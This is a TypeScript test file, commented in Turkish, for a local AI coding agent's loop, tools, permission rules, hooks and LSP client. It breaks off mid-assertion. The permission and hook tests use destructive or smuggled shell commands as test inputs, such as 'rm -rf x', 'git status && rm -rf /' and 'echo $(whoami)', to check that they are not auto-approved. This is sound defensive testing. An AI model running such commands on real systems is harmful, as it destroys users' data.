// Çalıştır: node electron/agent/agent.check.ts
import assert from 'node:assert/strict';
import path from 'node:path';
import type { AgentEvent, Message } from '../../src/types.ts';
import {
  actionSchema,
  extractTextToolCalls,
  parseAction,
  partialString,
  roleModel,
  ollama,
  splitThink,
  toAnthropic,
  toOllama,
  toOpenAI,
  withoutThinking,
  type LlmConfig,
} from './llm.ts';
import { cronMatches, dueJobs, intervalCron, nextRun, parseCron, type CronJob } from './cron.ts';
import {
  addCron,
  applyEdit,
  bashKey,
  checkpointFiles,
  finishedNotes,
  htmlToText,
  killAllBackground,
  listProjectFiles,
  listTasks,
  loadCheckpoints,
  newChat,
  parseDuckDuckGo,
  rewind,
  webSearch,
  runCommand,
  runTool,
  saveCheckpoints,
  skillText,
  startAgentTask,
  stopTask,
  toolDefs,
  turnBase,
  userQuestions,
} from './tools.ts';
import fs from 'node:fs';
import os from 'node:os';
import http from 'node:http';
import { decide, parseRules, toolDenied } from './rules.ts';
import {
  afterCheck,
  alwaysRule,
  autoAllowed,
  environment,
  projectFacts,
  toolGuide,
  chatMarkdown,
  contextReport,
  cutIndex,
  modelView,
  pastChatText,
  repeatGuard,
  reviewText,
  runAgent,
  sideQuestion,
  timing,
  type RunOptions,
} from './loop.ts';
import { createAgent, loadAgents, loadOutputStyles, loadSkills, parseFrontmatter, skillList, skillPrompt } from './skills.ts';
import { cleanCompletion, cleanNextEdit, fimMultiline, fimPrompt, stripFence } from './assist.ts';
import { editPermission, editSettings, hookToolName, interpret, loadHooks, matches, runHooks, settingsPath, type HookOutcome } from './hooks.ts';
import { closeLsp, lspAccess, rootOf, lspServers, lspStatus } from './lsp.ts';
import { definitions, repoMap } from './repomap.ts';
import {
  appendNote,
  importedDocs,
  initText,
  instructionDocs,
  loadRules,
  memoryDir,
  memorySection,
  noteFile,
  patternList,
  scopedInstructions,
} from './memory.ts';
import { specSlug, specText } from './spec.ts';
import { SAGENT_GUIDE } from './guide.ts';
import en from '../../src/i18n.en.ts';

// Gerçek ~/.claude'daki ajan/plugin'ler sonuçlara karışmasın (os.homedir() çağrı anında okunur).
process.env.USERPROFILE = process.env.HOME = fs.mkdtempSync(path.join(os.tmpdir(), 'sagent-home-'));

// runCommand: çıktı komut sürerken parça parça gelir (arayüzde canlı son satırlar).
{
  const parts: string[] = [];
  const r = await runCommand('echo bir && echo iki', os.tmpdir(), 'powershell', 20, undefined, t => parts.push(t));
  assert.equal(parts.join(''), r.output);
  assert.match(r.output, /bir[\s\S]*iki/);
}

// repeatGuard: aynı sonuçla tekrar sayılır, değişen çıktı (yoklama) ve düzenleme sıfırlar, örtüşen okuma yakın-tekrar
{
  const g = repeatGuard();
  const c = (name: string, args: Record<string, unknown>) => ({ id: 'x', name, args });
  const test = c('bash', { command: 'npm test' });
  assert.deepEqual(
    [1, 2, 3].map(() => g.record(test, 'FAIL', false)),
    [1, 2, 3],
    'aynı sonuç sayılır',
  );
  assert.equal(g.record(test, 'FAIL 2', false), 1, 'değişen çıktı ilerlemedir');
  g.record(test, 'FAIL 2', false);
  assert.equal(g.record(c('edit_file', { path: 'a' }), 'ok', true), 0);
  assert.equal(g.count(test), 0, 'düzenleme seriyi sıfırlar');
  assert.equal(g.record(c('read_file', { path: 'a', offset: 1, limit: 100 }), 'x', true), 1);
  assert.equal(g.record(c('read_file', { path: 'a', offset: 101, limit: 100 }), 'y', true), 1, 'sayfalama tekrar değil');
  assert.equal(g.record(c('read_file', { path: 'a', offset: 50, limit: 100 }), 'z', true), 2, 'örtüşen aralık tekrar');
  g.forgive(c('read_file', { path: 'a' }));
  assert.equal(g.count(c('read_file', { path: 'a', offset: 1 })), 0, 'devam: seri sıfır');
}

// Takılma bekçisi: akış başlayıp durursa bir kez yeniden denenir, ikincide hata ve kısmi yanıt korunur.
{
  timing.stallSec = 2;
  let n = 0;
  const statuses: string[] = [],
    errors: string[] = [];
  const srv = http
    .createServer((_req, res) => {
      n++;
      res.writeHead(200, { 'Content-Type': 'text/event-stream' });
      res.write(`data: ${JSON.stringify({ choices: [{ delta: { content: 'yarım ' } }] })}

`); // sonra sessiz
    })
    .listen(0);
  await new Promise(r => srv.once('listening', r));
  const tr = await runAgent({
    chat: newChat(os.tmpdir()),
    llm: { kind: 'openai', url: `http://127.0.0.1:${(srv.address() as any).port}/v1/chat/completions`, model: 'fake', maxTokens: 64 },
    ctx: 32_000,
    shell: 'bash',
    maxTurns: 4,
    timeoutSec: 10,
    transcript: [],
    userMessage: { role: 'user', content: 'x' },
    signal: new AbortController().signal,
    emit: e => {
      if (e.type === 'status') statuses.push(e.text);
      if (e.type === 'error') errors.push(e.message);
    },
    ask: async () => ({ allow: true }),
    getMode: () => 'default',
    setMode: () => {},
    describeError: e => String(e),
    hooks: [],
    sessionId: 's',
  });
  srv.closeAllConnections();
  srv.close();
  timing.stallSec = 120;
  assert.equal(n, 2, 'bir kez yeniden denenir');
  assert.ok(statuses.some(t => t.includes('yeniden gönderiliyor')) && statuses.some(t => t.includes('durgun')), statuses.join(' | '));
  assert.ok(errors.length === 1 && errors[0].includes('takıldı'), errors.join());
  assert.equal(tr.at(-1)?.content, 'yarım ', 'kısmi yanıt korunur');
}

// Prefill yüzdesi: llama.cpp prompt_progress gerçek yüzde verir; sonraki istekte ölçülen hızla tahmin (~) yapılır.
{
  const bodies: any[] = [],
    events: AgentEvent[] = [];
  const srv = http
    .createServer((req, res) => {
      let body = '';
      req.on('data', c => (body += c));
      req.on('end', async () => {
        bodies.push(JSON.parse(body));
        res.writeHead(200, { 'Content-Type': 'text/event-stream' });
        const send = (j: unknown) => res.write(`data: ${JSON.stringify(j)}\n\n`);
        if (bodies.length === 1)
          send({ choices: [{ delta: { role: 'assistant', content: null } }], prompt_progress: { total: 3000, cache: 1000, processed: 2000, time_ms: 5 } });
        else await new Promise(r => setTimeout(r, 1600)); // ikinci istekte prefill "sürüyor"
        send({ choices: [{ delta: { content: 'tamam' }, finish_reason: 'stop' }] });
        res.end('data: [DONE]\n\n');
      });
    })
    .listen(0);
  await new Promise(r => srv.once('listening', r));
  const chat = newChat(os.tmpdir());
  const opts = (content: string): RunOptions => ({
    chat,
    llm: { kind: 'openai', url: `http://127.0.0.1:${(srv.address() as any).port}/v1/chat/completions`, model: 'fake', maxTokens: 64, promptProgress: true },
    ctx: 64_000,
    shell: 'bash',
    maxTurns: 2,
    timeoutSec: 10,
    transcript: [],
    userMessage: { role: 'user', content },
    signal: new AbortController().signal,
    emit: e => events.push(e),
    ask: async () => ({ allow: true }),
    getMode: () => 'default',
    setMode: () => {},
    describeError: e => String(e),
    hooks: [],
    sessionId: 's',
  });
  await runAgent(opts('x'));
  await runAgent(opts('y'.repeat(8000)));
  srv.close();
  const pcts = events.flatMap(e => (e.type === 'progress' && e.pct !== undefined ? [e] : []));
  assert.equal(bodies[0].return_progress, true, "llama.cpp'ya return_progress gider");
  assert.ok(
    pcts.some(e => e.pct === 50 && !e.est),
    'gerçek yüzde: (2000-1000)/(3000-1000)',
  );
  assert.ok(
    pcts.some(e => e.est && e.pct! > 0),
    JSON.stringify(pcts),
  );
}

// applyEdit
const ok = (r: ReturnType<typeof applyEdit>) => {
  assert.ok(!('error' in r), JSON.stringify(r));
  return r as Exclude<typeof r, { error: string }>;
};
let r = ok(applyEdit('a\r\nb\r\nc\r\n', 'b\nc', 'B\nC', false));
assert.equal(r.text, 'a\r\nB\r\nC\r\n', 'CRLF korunur');
assert.equal(r.startLine, 2);
assert.deepEqual(
  [r.removed, r.added],
  [
    ['b', 'c'],
    ['B', 'C'],
  ],
);
r = ok(applyEdit('a\nb\nc\n', 'b\nc', 'b\nc\nd\ne', false));
assert.deepEqual([r.startLine, r.removed, r.added], [4, [], ['d', 'e']], "tekrarlanan bağlam satırları diff'e girmez");
r = ok(applyEdit('a\nb\nc\n', 'a\nb\nc', 'a\nX\nc', false));
assert.deepEqual([r.startLine, r.removed, r.added], [2, ['b'], ['X']], 'baş ve son ortak satırlar kırpılır');
assert.match((applyEdit('x x', 'x', 'y', false) as { error: string }).error, /2 places/, 'birden çok eşleşme reddedilir');
assert.equal(ok(applyEdit('x x', 'x', 'y', true)).text, 'y y', 'replace_all');
assert.equal(ok(applyEdit('foo\nbar\n', '2\tbar', '2\tbaz', false)).text, 'foo\nbaz\n', 'read_file satır numarası öneki temizlenir');
assert.ok('error' in applyEdit('abc', 'zzz', 'y', false), 'bulunamayan metin');
assert.ok('error' in applyEdit('abc', '', 'y', false), 'boş old_string');

// Metin içi araç çağrısı ve <think>
const t = extractTextToolCalls('Bakıyorum.\n<tool_call>{"name":"read_file","arguments":{"path":"a.ts"}}</tool_call>');
assert.equal(t.text, 'Bakıyorum.');
assert.deepEqual(
  t.calls.map(c => [c.name, c.args]),
  [['read_file', { path: 'a.ts' }]],
);
assert.equal(extractTextToolCalls('<tool_call>bozuk</tool_call>').calls.length, 0, 'bozuk JSON metinde kalır');
assert.deepEqual(splitThink('<think>hmm</think>\ncevap'), { reasoning: 'hmm', text: 'cevap' });
assert.deepEqual(splitThink('<thi'), { text: '', reasoning: '' }, 'yarım etiket beklenir');
assert.deepEqual(splitThink('hmm</think>cevap'), { reasoning: 'hmm', text: 'cevap' }, 'açılış etiketi şablonda kalmış');

// Mesaj dönüşümleri
const convo: Message[] = [
  { role: 'user', content: 'oku', attached: 'EK', images: ['data:image/png;base64,QUJD'] },
  {
    role: 'assistant',
    content: '',
    toolCalls: [
      { id: 'c1', name: 'read_file', args: { path: 'a' } },
      { id: 'c2', name: 'glob', args: { pattern: '*' } },
    ],
  },
  { role: 'tool', toolCallId: 'c1', name: 'read_file', content: '1\tx' },
  { role: 'tool', toolCallId: 'c2', name: 'glob', content: 'a', meta: { isError: true } },
];
const oa = toOpenAI('SYS', convo) as any[];
assert.equal(oa[0].content, 'SYS');
assert.equal(oa[1].content[0].text.includes('EK'), true, 'ek dosyalar metne eklenir');
assert.equal(oa[1].content[1].image_url.url, 'data:image/png;base64,QUJD');
assert.equal(oa[2].tool_calls[0].function.arguments, '{"path":"a"}');
assert.equal(oa[3].tool_call_id, 'c1');
const ol = toOllama('SYS', convo) as any[];
assert.deepEqual(ol[1].images, ['QUJD'], 'Ollama: data: öneki atılır');
assert.deepEqual(ol[2].tool_calls[0].function.arguments, { path: 'a' }, 'Ollama: argümanlar nesne');
assert.equal(ol[3].tool_name, 'read_file');
const an = toAnthropic(convo);
assert.deepEqual(
  an.map(m => m.role),
  ['user', 'assistant', 'user'],
  'araç sonuçları tek user mesajında birleşir',
);
assert.deepEqual(
  an[2].content.map((b: any) => [b.tool_use_id, b.is_error ?? false]),
  [
    ['c1', false],
    ['c2', true],
  ],
);

// Bağlam: özet sonrası görünüm, kesme noktası araç sonucunu bölmez
const long: Message[] = [
  { role: 'user', content: 'eski' },
  { role: 'user', content: 'ÖZET', summary: true },
  { role: 'assistant', content: '', toolCalls: [{ id: 'x', name: 'bash', args: {} }] },
  { role: 'tool', toolCallId: 'x', name: 'bash', content: 'y'.repeat(1000), trimmed: true },
  { role: 'tool', content: 'eski format' },
];
const view = modelView(long);
assert.equal(view[0].content, 'ÖZET', 'özetten öncesi görünmez');
assert.match(view[2].content, /removed/, 'düşürülen çıktı kısa notla gider');
assert.equal(view[3].role, 'user', 'toolCallId olmayan eski araç mesajı user olur');
const calls: Message[] = [
  { role: 'user', content: 'a' },
  {
    role: 'assistant',
    content: '',
    toolCalls: [
      { id: 'p', name: 'glob', args: {} },
      { id: 'q', name: 'glob', args: {} },
    ],
  },
  { role: 'tool', toolCallId: 'p', name: 'glob', content: 'y'.repeat(1000) },
  { role: 'tool', toolCallId: 'q', name: 'glob', content: 'ok' },
];
assert.equal(cutIndex(calls, 0, 100), 4, 'kuyruk yetim araç sonucuyla başlamaz');
// @ geçmiş sohbet: son özetten sonrası, araç çağrısı ve sonucuyla; uzunsa baş + son
const past = pastChatText(long, 10_000);
assert.ok(past.startsWith('[earlier summary]\nÖZET') && !past.includes('eski\n'), `özetten öncesi yok: ${past.slice(0, 80)}`);
assert.match(past, /→ bash\(\{\}\)\n\n\[tool result: bash\]\n\[Old tool output removed/);
const big = pastChatText(
  [
    { role: 'user', content: 'BAŞ' + 'a'.repeat(5000) },
    { role: 'assistant', content: 'b'.repeat(5000) + 'SON' },
  ],
  1000,
);
assert.ok(big.length < 1010 && big.includes('BAŞ') && big.endsWith('SON') && big.includes('\n…\n'), 'bütçe: baş + son');

// İzinler
const root = path.resolve('proj');
const chat = newChat(root);
const edit = { kind: 'edit' as const, path: path.join(root, 'a.ts'), request: { tool: 'edit_file', title: '' } };
assert.equal(autoAllowed('default', edit, chat), false);
assert.equal(autoAllowed('acceptEdits', edit, chat), true);
assert.equal(autoAllowed('acceptEdits', { ...edit, path: path.resolve('baska/a.ts') }, chat), false, 'proje dışı düzenleme sorulur');
assert.equal(autoAllowed('bypass', edit, chat), true);
assert.equal(autoAllowed('bypass', { kind: 'plan', request: { tool: 'exit_plan_mode', title: '' } }, chat), false, 'plan onayı her zaman sorulur');
const bash = (command: string) => ({ kind: 'bash' as const, key: bashKey(command) ?? undefined, request: { tool: 'bash', title: '', command } });
assert.equal(autoAllowed('default', bash('git status'), chat), true, 'güvenli komut');
assert.equal(autoAllowed('default', bash('git diff --output=x'), chat), false, '--output dosyaya yazar');
assert.equal(autoAllowed('default', bash('npm test'), chat), false);
chat.allow.add('npm test');
assert.equal(autoAllowed('default', bash('npm test -- --watch'), chat), true, 'oturum izni');
assert.equal(bashKey('npm run build --prod'), 'npm run build');
assert.equal(bashKey('rm -rf x'), 'rm -rf x', 'bayraklı komut: tamamı');
assert.equal(alwaysRule(bash('python')), 'Bash(python)', 'tek kelime önek olmaz');
assert.equal(bashKey('git status && rm -rf /'), null, 'birleşik komut anahtarsız');
assert.equal(bashKey('echo $(whoami)'), null);

// Web
assert.equal(
  htmlToText('<script>x</script><h2>Başlık</h2><p>a &amp; b <a href="/d">link</a></p>', 'https://e.com/'),
  '## Başlık\na & b link (https://e.com/d)',
);
const ddg = parseDuckDuckGo(
  '<a rel="nofollow" class="result__a" href="//duckduckgo.com/l/?uddg=https%3A%2F%2Fex.com%2F">Ex <b>ample</b></a><a class="result__snippet">snip &amp; more</a>',
);
assert.deepEqual(ddg, [{ title: 'Ex ample', url: 'https://ex.com/', snippet: 'snip & more' }]);
{
  // SearXNG JSON ve eksik ayar hataları
  const srv = http.createServer((req, res) => {
    assert.match(req.url!, /^\/search\?q=a%20b&format=json$/);
    res.end(JSON.stringify({ results: [{ title: 'T', url: 'https://t.com', content: 'c' }] }));
  });
  await new Promise<void>(ok => srv.listen(0, '127.0.0.1', ok));
  const url = `http://127.0.0.1:${(srv.address() as { port: number }).port}/`;
  assert.deepEqual(await webSearch('a b', { provider: 'searxng', url }, AbortSignal.timeout(5000)), [{ title: 'T', url: 'https://t.com', snippet: 'c' }]);
  srv.close();
  await assert.rejects(webSearch('x', { provider: 'searxng' }, AbortSignal.timeout(5000)), /SearXNG address/);
  await assert.rejects(webSearch('x', { provider: 'brave', key: ' ' }, AbortSignal.timeout(5000)), /Brave Search API key/);
}
{
  // Ollama model indirme: satir satir JSON, parcali gelse de; hata satiri firlatir
  const srv = http.createServer((req, res) => {
    let body = '';
    req
      .on('data', c => (body += c))
      .on('end', () => {
        const { model } = JSON.parse(body);
        if (model === 'yok') return res.end('{"status":"pulling manifest"}\n{"error":"file does not exist"}\n');
        res.write('{"status":"pulling a","total":10,"comp');
        setTimeout(() => res.end('leted":4}\n{"status":"success"}\n'), 20);
      });
  });
  await new Promise<void>(ok => srv.listen(0, '127.0.0.1', ok));
  const base = `http://127.0.0.1:${(srv.address() as { port: number }).port}`;
  const seen: unknown[] = [];
  await ollama.pull(base, 'm', p => seen.push(p), AbortSignal.timeout(5000));
  assert.deepEqual(seen, [{ status: 'pulling a', total: 10, completed: 4 }, { status: 'success' }]);
  await assert.rejects(
    ollama.pull(base, 'yok', () => {}, AbortSignal.timeout(5000)),
    /file does not exist/,
  );
  srv.close();
}

// .gitignore: kökteki ve alt klasördekiler (kendi klasörüne göre)
const proj = fs.mkdtempSync(path.join(os.tmpdir(), 'sagent-ig-'));
for (const [p, c] of Object.entries({
  '.gitignore': 'dist\n',
  'dist/x.js': '',
  'sub/.gitignore': '/target\n',
  'sub/target/a.o': '',
  'sub/src/target.rs': '',
  'target/keep.txt': '',
  'a.ts': '',
})) {
  fs.mkdirSync(path.dirname(path.join(proj, p)), { recursive: true });
  fs.writeFileSync(path.join(proj, p), c);
}
assert.deepEqual((await listProjectFiles(proj)).sort(), ['.gitignore', 'a.ts', 'sub/.gitignore', 'sub/src/target.rs', 'target/keep.txt']);
fs.rmSync(proj, { recursive: true });

// Skill'ler: ön bilgi, keşif, argüman yerleştirme
assert.deepEqual(parseFrontmatter('---\r\nname: rev\r\ndescription: >\r\n  Reviews code.\r\n  Use on PRs.\r\nbody-less: "q: x"\r\n---\r\nGövde').data, {
  name: 'rev',
  description: 'Reviews code. Use on PRs.',
  'body-less': 'q: x',
});
assert.equal(parseFrontmatter('düz metin').body, 'düz metin');
const sp = fs.mkdtempSync(path.join(os.tmpdir(), 'sagent-sk-'));
for (const [p, c] of Object.entries({
  '.claude/skills/zz-rev/SKILL.md': '---\ndescription: Review $ARGUMENTS\n---\nReview $ARGUMENTS[1] in ${CLAUDE_SKILL_DIR}',
  '.claude/skills/zz-hidden/SKILL.md': '---\nname: zz-hidden\ndescription: x\ndisable-model-invocation: true\n---\nX',
  '.claude/commands/zz-fix.md': '# Fix the bug\nSteps',
  '.claude/commands/zz-rev.md': 'skill aynı adlı komutu gölgeler',
})) {
  fs.mkdirSync(path.dirname(path.join(sp, p)), { recursive: true });
  fs.writeFileSync(path.join(sp, p), c);
}
const sk = (await loadSkills(sp)).filter(s => s.file.startsWith(sp));
assert.deepEqual(
  sk.map(s => [s.name, s.description, s.model]),
  [
    ['zz-fix', 'Fix the bug', true],
    ['zz-hidden', 'x', false],
    ['zz-rev', 'Review $ARGUMENTS', true],
  ],
);
assert.doesNotMatch(skillList(sk), /zz-hidden/, 'disable-model-invocation listede yok');
const rev = sk.find(s => s.name === 'zz-rev')!;
assert.equal(await skillPrompt(rev, 'a "b c"'), `Base directory for this skill: ${path.dirname(rev.file)}\n\nReview b c in ${path.dirname(rev.file)}`);
assert.match(await skillPrompt(sk[0], 'x$&y'), /Steps\n\nARGUMENTS: x\$&y$/, 'yer tutucu yoksa sona eklenir, $& bozulmaz');
fs.writeFileSync(rev.file, 'Durum: !`echo sagent-ok` ve !`echo hayir` · a!`b`');
const skCtx = (allow: (c?: string) => boolean) => ({
  chat: newChat(sp),
  shell: 'powershell' as const,
  timeoutSec: 20,
  signal: new AbortController().signal,
  resultCap: 4000,
  setMode() {},
  permit: async (a: any) => ({ allow: allow(a.request.command) }),
});
assert.match(
  await skillText(
    rev,
    '',
    skCtx(c => c !== 'echo hayir'),
  ),
  /Durum: sagent-ok ve \[the user denied this command\] · a!`b`$/,
  '!`komut` izinle çalışır, kelime içindeki dokunulmaz',
);
fs.rmSync(sp, { recursive: true });

// Editör yardımları
assert.equal(fimPrompt('qwen2.5-coder:7b', 'a', 'b'), '<|fim_prefix|>a<|fim_suffix|>b<|fim_middle|>');
assert.equal(fimPrompt('deepseek-coder', 'a', 'b'), '<｜fim▁begin｜>a<｜fim▁hole｜>b<｜fim▁end｜>');
assert.equal(cleanCompletion('x = 1;\n  return x;\nexport default f;', '\n\nexport default f;\n'), 'x = 1;\n  return x;', 'sonek tekrarı kesilir');
assert.equal(cleanNextEdit('```ts\n<|region_start|>\nlet a<|cursor|> = 1;\n<|region_end|>\n```'), 'let a = 1;', 'tahmin çıktısı temizlenir');
assert.equal(cleanNextEdit('  x();\n  y();'), '  x();\n  y();', 'girinti korunur');
assert.equal(cleanCompletion('if (a) {\n  b();\n}', '\n}\n'), 'if (a) {\n  b();\n}', 'tek } satırı kesme sebebi değil');
assert.equal(cleanCompletion('abc<|endoftext|>zzz  ', ''), 'abc');
assert.equal(cleanCompletion('  a + b', ';\n}', '  return '), 'a + b', 'imleçten önceki boşluk tekrarlanmaz');
assert.equal(cleanCompletion('  a + b', ';\n}', '  return'), '  a + b', 'önce boşluk yoksa dokunulmaz');
assert.equal(cleanCompletion('a + b;\n  next();', '', '  return '), 'a + b;', 'satır ortasında tek satır');
assert.equal(
  cleanCompletion('x = 1\n    return x\n\ndef g():\n    pass', '', 'def f():\n    '),
  'x = 1\n    return x',
  'boş satır: girintinin dışına çıkınca biter',
);
assert.equal(cleanCompletion('\n  return 1;\n}\nfunction g() {}', '', 'function f() {'), '\n  return 1;\n}', '{ sonrası: kapanan } dahil, sonrası kesilir');
assert.equal(cleanCompletion('\n  return 1;\n}\nfunction g() {}', '\n}\n', 'function f() {'), '\n  return 1;', 'editörün eklediği } tekrarlanmaz');
assert.equal(cleanCompletion('\n    return 1\ndef g(): pass', '', 'def f():'), '\n    return 1', ': sonrası: blok dışı satır kesilir');
assert.ok(fimMultiline('a\n  ') && fimMultiline('f(x => ') && fimMultiline('const f = () =>') && !fimMultiline('  return a'));
assert.equal(stripFence('```ts\n  const a = 1;\n```'), '  const a = 1;', 'çit soyulur, girinti kalır');
assert.equal(stripFence('\n  x()\n\n'), '  x()');
assert.equal(stripFence('<selection>\nx\n</selection>'), 'x');

// Hook'lar
const hk = (event: Parameters<typeof interpret>[0], code: number | null, stdout: string, stderr = '') => {
  const out = { context: [] as string[], notices: [] as string[] } as HookOutcome;
  interpret(event, code, stdout, stderr, out, 'cmd');
  return out;
};
assert.equal(hk('PreToolUse', 2, '', 'rm yasak\n').block, 'rm yasak', 'çıkış 2 = engel, stderr gerekçe');
assert.match(hk('PreToolUse', 1, '', 'boom').notices[0], /boom/, 'diğer kodlar sadece uyarı');
assert.deepEqual(hk('PreToolUse', 1, '').block, undefined);
assert.equal(hk('PreToolUse', 0, '{"hookSpecificOutput":{"permissionDecision":"deny","permissionDecisionReason":"hayır"}}').block, 'hayır');
assert.equal(hk('PreToolUse', 0, '{"hookSpecificOutput":{"permissionDecision":"allow"}}').allow, true);
assert.equal(hk('Stop', 0, '{"decision":"block","reason":"testleri çalıştır"}').block, 'testleri çalıştır');
assert.equal(hk('Stop', 0, '{"continue":false,"stopReason":"yeter"}').stop, 'yeter');
assert.deepEqual(hk('UserPromptSubmit', 0, 'bugün cuma\n').context, ['bugün cuma'], 'düz stdout bağlama');
assert.deepEqual(hk('PostToolUse', 0, 'gürültü').context, [], 'PostToolUse düz stdout modele gitmez');
assert.ok(matches('Edit|Write', ['Write', 'write_file']) && matches('', ['x']) && matches('mcp__gh__.*', ['mcp__gh__issue']));
assert.ok(!matches('Edit', ['NotebookEdit']) && matches('edit_file', ['Edit', 'edit_file']), 'tam eşleşme, Sagent adı da olur');
assert.equal(hookToolName('bash'), 'Bash');

const hp = fs.mkdtempSync(path.join(os.tmpdir(), 'sagent-hooks-'));
const hookJs = path.join(hp, 'hook.js').replaceAll('\\', '/');
fs.writeFileSync(
  hookJs,
  `let s = ''; process.stdin.on('data', d => s += d).on('end', () => {
  const j = JSON.parse(s);
  if (String(j.tool_input?.command).includes('rm ')) { console.error('rm yasak'); process.exit(2); }
  console.log(JSON.stringify({ hookSpecificOutput: { additionalContext: j.hook_event_name + ':' + j.tool_name + ':' + (process.env.CLAUDE_PROJECT_DIR === j.cwd) } }));
});`,
);
fs.mkdirSync(path.join(hp, '.claude'));
fs.writeFileSync(
  path.join(hp, '.claude', 'settings.json'),
  JSON.stringify({
    hooks: {
      PreToolUse: [{ matcher: 'Bash', hooks: [{ type: 'command', command: `node "${hookJs}"` }] }],
      Stop: [
        {
          hooks: [
            { type: 'command', command: 'x', timeout: 5 },
            { type: 'prompt', prompt: 'desteklenmiyor' },
          ],
        },
      ],
    },
  }),
);
const set = await loadHooks(hp, path.join(hp, 'nohome'));
assert.deepEqual(
  set.hooks.map(h => [h.event, h.matcher, h.scope, h.timeout]),
  [
    ['PreToolUse', 'Bash', 'project', 60],
    ['Stop', '', 'project', 5],
  ],
);
assert.ok(set.projectKey && set.errors.length === 0);
const sig = new AbortController().signal;
const pre = (command: string) =>
  runHooks(set.hooks, 'PreToolUse', { tool_name: 'Bash', tool_input: { command } }, { root: hp, signal: sig, names: ['Bash', 'bash'] });
assert.equal((await pre('rm -rf x')).block, 'rm yasak', 'gerçek komut: çıkış 2 engeller');
assert.deepEqual((await pre('ls')).context, ['PreToolUse:Bash:true'], 'stdin JSON + CLAUDE_PROJECT_DIR');
assert.deepEqual(
  await runHooks(set.hooks, 'PreToolUse', {}, { root: hp, signal: sig, names: ['Read'] }),
  { context: [], notices: [] },
  'uymayan matcher çalışmaz',
);
fs.writeFileSync(path.join(hp, '.claude', 'settings.local.json'), '{"disableAllHooks": true}');
assert.equal((await loadHooks(hp, path.join(hp, 'nohome'))).hooks.length, 0, 'disableAllHooks');
fs.writeFileSync(path.join(hp, '.claude', 'settings.local.json'), '{bozuk');
assert.equal((await loadHooks(hp, path.join(hp, 'nohome'))).errors.length, 1, 'bozuk JSON bildirilir');
fs.rmSync(hp, { recursive: true });

// LSP: sahte sunucuyla çerçeveleme, didOpen/didChange, iki aşamalı tanı yayını, sunucudan istek ve sorgular
const FAKE_LSP = String.raw`let buf = Buffer.alloc(0), config = null, pushed = null;
const FAIL = process.argv.includes('--fail'), PULL = process.argv.includes('--pull'), texts = {};
const diagsOf = text => text.split('\n').flatMap((l, line) => l.includes('bad') ? [{ range: rng(line, l.indexOf('bad')), severity: 1, message: 'bad thing\n  details', source: 'fake', code: 7 }] : []);
const send = m => { const b = Buffer.from(JSON.stringify({ jsonrpc: '2.0', ...m })); process.stdout.write('Content-Length: ' + b.length + '\r\n\r\n'); process.stdout.write(b); };
const rng = (line, c) => ({ start: { line, character: c }, end: { line, character: c + 3 } });
process.stdin.on('data', d => {
  buf = Buffer.concat([buf, d]);
  for (;;) {
    const i = buf.indexOf('\r\n\r\n'); if (i < 0) return;
    const n = +/Content-Length: (\d+)/.exec(buf.subarray(0, i).toString())[1];
    if (buf.length < i + 4 + n) return;
    const m = JSON.parse(buf.subarray(i + 4, i + 4 + n).toString()); buf = buf.subarray(i + 4 + n);
    if (m.id === 'cfg') config = m.result;
    else if (m.method === 'workspace/didChangeConfiguration') pushed = m.params.settings;
    else if (m.method === 'initialize' && FAIL) send({ id: m.id, error: { code: -32603, message: 'no runtime' } });
    else if (m.method === 'initialize') { send({ id: 'cfg', method: 'workspace/configuration', params: { items: [{ section: 'fake.opt' }] } }); send({ id: m.id, result: { capabilities: PULL ? { diagnosticProvider: {} } : {} } }); }
    else if (m.method === 'textDocument/didOpen' || m.method === 'textDocument/didChange') {
      const uri = m.params.textDocument.uri, text = m.params.textDocument.text ?? m.params.contentChanges[0].text;
      texts[uri] = text;
      if (PULL) continue;
      send({ method: 'textDocument/publishDiagnostics', params: { uri, diagnostics: [] } });
      setTimeout(() => send({ method: 'textDocument/publishDiagnostics', params: { uri, diagnostics: diagsOf(text) } }), 200);
    }
    else if (m.method === 'textDocument/diagnostic') send({ id: m.id, result: { kind: 'full', items: diagsOf(texts[m.params.textDocument.uri]) } });
    else if (m.method === 'textDocument/hover') send({ id: m.id, result: { contents: { kind: 'markdown', value: 'pos ' + m.params.position.line + ':' + m.params.position.character + ' cfg ' + JSON.stringify(config) + ' push ' + JSON.stringify(pushed?.fake?.opt) } } });
    else if (m.method === 'textDocument/definition') send({ id: m.id, result: [{ targetUri: m.params.textDocument.uri, targetRange: rng(0, 0), targetSelectionRange: rng(0, 9) }] });
    else if (m.method === 'textDocument/documentSymbol') send({ id: m.id, result: [{ name: 'foo', kind: 12, range: rng(0, 0), selectionRange: rng(0, 9), children: [{ name: 'x', kind: 13, range: rng(1, 6), selectionRange: rng(1, 6) }] }] });
    else if (m.id !== undefined && m.method) send({ id: m.id, result: null });
  }
});`;
const lp = fs.mkdtempSync(path.join(os.tmpdir(), 'sagent-lsp-'));
fs.writeFileSync(path.join(lp, 'server.js'), FAKE_LSP);
const lspCfg = lspServers(
  JSON.stringify({
    broken: { command: process.execPath, args: [path.join(lp, 'server.js'), '--fail'], extensionToLanguage: { '.fk': 'fake' } },
    fake: { command: process.execPath, args: [path.join(lp, 'server.js')], extensionToLanguage: { '.fk': 'fake' }, settings: { fake: { opt: 42 } } },
    pull: { command: process.execPath, args: [path.join(lp, 'server.js'), '--pull'], extensionToLanguage: { '.fp': 'fp' } },
    missing: { command: 'sagent-olmayan-sunucu', extensionToLanguage: { '.zz': 'zz' } },
    typescript: { disabled: true },
  }),
);
assert.ok(!lspCfg.error && !lspCfg.servers.typescript && lspCfg.servers.python, 'ekleme, ezme, kapatma');
assert.match(lspServers('{"x":{"command":"y"}}').error!, /extensionToLanguage/);
assert.equal(rootOf([lp, path.join(lp, 'ic')], path.join(lp, 'ic', 'x.fk')), path.join(lp, 'ic'), 'iç içe klasörde en derini');
assert.equal(rootOf([lp], path.join(path.dirname(lp), 'baska.fk')), undefined);
const lsp = lspAccess([lp], lspCfg.servers, 5000)!;
const src = path.join(lp, 'a.fk');
fs.writeFileSync(src, 'function foo() {\n  let x = bad;\n}\n');
assert.match(
  await lsp.diagnose(src, fs.readFileSync(src, 'utf8'), sig),
  /a\.fk \(1 error, 0 warnings\):\n {2}2:11 error: bad thing details \[fake 7\]/,
  'ilk (boş) yayından sonra gelen tanılar beklenir',
);
assert.match(lspStatus(lspCfg).servers.find(s => s.name === 'broken')!.error!, /no runtime/, 'başlatılamayan sunucu atlanır, sıradaki kullanılır');
assert.match(await lsp.diagnose(path.join(lp, 'c.fp'), 'x = bad\n', sig), /c\.fp \(1 error/, 'pull tanıları');
assert.equal(
  (await lsp.query('hover', src, 2, 'x', sig)).text,
  'pos 1:6 cfg [42] push 42',
